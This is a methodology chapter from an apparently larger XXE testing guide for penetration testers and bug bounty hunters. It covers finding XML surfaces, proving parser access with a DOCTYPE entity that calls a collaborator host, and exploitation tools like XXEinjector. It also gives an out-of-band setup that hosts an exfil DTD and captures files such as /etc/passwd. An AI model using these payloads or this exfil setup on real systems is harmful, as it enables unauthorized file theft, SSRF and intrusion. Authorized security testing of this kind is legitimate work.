# Methodology & Tooling

A repeatable workflow for finding XXE across an app or a wide scope, plus the tools
that make each step fast and the OOB infrastructure you'll need.

---

## End-to-end workflow

### 1. Find every XML surface
- Proxy everything through **Burp**/Caido/ZAP. Grep history for `<?xml`, `text/xml`,
  `application/xml`, `+xml`, `soap`, `SAMLResponse`, and uploads of
  `.svg/.docx/.xlsx/.pptx/.odt/.xml/.gpx/.kml/.plist/.pdf`.
- For **every JSON endpoint**, try the Content-Type switch once (`02` §3) — flip to
  `application/xml`, send an XML body.
- For **every upload**, ask "is this XML underneath?" (SVG/OOXML/ODF/plist/GPX/KML/
  PDF-XMP — yes).
- Note which surfaces are **blind** (imports, async workers, SAML, thumbnailers) and
  plan OOB from the start.

### 2. Prove a parser touches it + classify the channel
- Inject a benign `DOCTYPE` with an entity to a **Collaborator/interactsh** host:
  `<!DOCTYPE r [<!ENTITY % x SYSTEM "http://‹id›.‹collab›/p">%x;]>`.
- Any DNS/HTTP hit ⇒ XXE. Then determine the output channel (`01`): does `&x;` reflect?
  do errors leak? is it OOB-only?

### 3. Fingerprint the parser
- Read error strings / stack traces / framework headers (`06` cheats). The engine
  decides which wrappers (`php://filter`, `expect:`, `jar:`) and bypasses are live.

### 4. Pick the technique
- In-band → `03` §A/§B. Blind → `04`. Error-only → `04`/`05`. No DOCTYPE → XInclude
  (`05`). Filter/WAF → `06`. File format → `02`.

### 5. Weaponize + escalate
- Minimal proof (`/etc/hostname` or one OOB ping) → then escalate per `07` (source,
  secrets, SSRF/metadata, RCE, SAML) to the highest safe rung.

### 6. Document
- Variant, injection point, parser, minimal PoC + hosted DTD, the resolved value, the
  channel/bypass used, highest impact, remediation (`07` checklist).

---

## Testing specific surfaces

- **Raw XML / REST:** set up match/replace in Burp to append your `DOCTYPE` to every
  XML body; Repeater for per-node reflection tests.
- **JSON APIs:** NetSPI **Content-Type Converter** extension auto-rewrites JSON↔XML.
- **SVG/OOXML/ODF uploads:** generate with **`oxml_xxe`** (GUI; injects into Office/
  OpenOffice/PDF/SVG) and **`docem`** (CLI; embeds payloads into DOCX/XLSX/PPTX/ODT and
  mutates all parts). Rebuild archives with `zip`, not `7z`.
- **SAML:** decode the `SAMLResponse` (base64 + maybe inflate), inject the `DOCTYPE`
  into Response/Assertion, re-encode/re-deflate, resubmit. **SAML Raider** (Burp) helps
  manipulate and re-sign.
- **SOAP/WSDL:** Burp + the WSDL to enumerate operations; inject into the envelope,
  try the CDATA-wrapped DOCTYPE variant if rejected.

---

## Tools

### Exploitation
- **XXEinjector** (Ruby) — automates OOB file read + directory enumeration, hosts the
  DTD, runs an FTP exfil server, handles chunking and the error-based/`php://filter`
  variants. The workhorse for blind XXE at depth.
- **oxml_xxe** — inject XXE into Office/OpenDocument/PDF/SVG/other XML-based formats.
- **docem** — CLI generator that embeds payloads across all parts of OOXML/ODF docs.
- **230-OOB / xxeftp / xxeserv** — lightweight FTP/HTTP responders for OOB exfil of
  multi-line data.
- **SAML Raider**, **NetSPI Content-Type Converter** — Burp extensions (above).

### Detection / scanning
- **Burp Suite** — Collaborator (OAST), Repeater, Intruder, match/replace; the
  **active scanner** flags XXE and "XML entity expansion".
- **interactsh** — self-hostable OAST for DNS/HTTP/FTP callbacks and DTD hosting.
- **Nuclei** — templated XXE/CVE checks (SharePoint, SimpleSAMLphp, Jenkins plugins,
  etc.) for wide-scope sweeps.
- **GoSecure `dtd-finder`** — scans a host (or extracted filesystem) for usable local
  DTDs and **generates the exact gadget** for each (`05`).
- **`defusedxml`**-style awareness — if the app ships it, XXE is likely dead; move on.

### Recon / scope
- Standard web recon (`katana`, `gau`, `waybackurls`) to surface `.xml`/`soap`/
  `?wsdl`/`SAMLResponse` endpoints and XML upload forms across a wide scope.

### Payload sources
- PortSwigger XXE labs & cheat sheet (foundation).
- **PayloadsAllTheThings → XXE Injection**, HackTricks XXE (local-DTD lists, wrappers).
- OWASP XXE Prevention Cheat Sheet (invert it to know what's misconfigured).

---

## OOB infrastructure quickstart

```bash
# 1) Detection: DNS+HTTP+FTP OAST
interactsh-client                       # or use Burp Collaborator

# 2) Host the exfil DTD + log HTTP exfil params
python3 -m http.server 80               # serves x.dtd; watch access log for ?d=...

# 3) FTP exfil (captures multi-line /etc/passwd where HTTP truncates)
#    use xxeftp / xxeserv / lc/230-OOB on :2121

# 4) Decode received data
echo '‹BASE64›' | base64 -d
```

Host the DTD on the scheme the target can reach; if HTTP egress is blocked, fall back
to the **local-DTD gadget** (`05`, no outbound traffic).

---

## Scaling across a wide scope (bug bounty)

```
surfaces (XML bodies, JSON→XML, uploads, SAML, SOAP, feeds)
  → DOCTYPE+parameter-entity ping to one OAST host, tagged per surface
  → any callback ⇒ fingerprint parser ⇒ classify channel (reflect/error/OOB)
  → in-band: read /etc/hostname; blind: XXEinjector OOB; error-only: local-DTD gadget
  → escalate highest safe rung (source → secrets → SSRF/metadata → RCE/SAML)
  → document with minimal PoC + hosted DTD
```

**Blind everywhere:** plant the tagged parameter-entity ping in every XML surface
(including SVG/DOCX/SAML uploads and async imports) and let it marinate — late fires in
internal workers are common.

> ⚑ A scanner "XXE" or a lone Collaborator ping still needs manual channel
> classification and a read/impact proof before you report it. Keep callbacks on your
> own infrastructure, reads on proof files, and all activity within the authorized
> scope and rate limits.
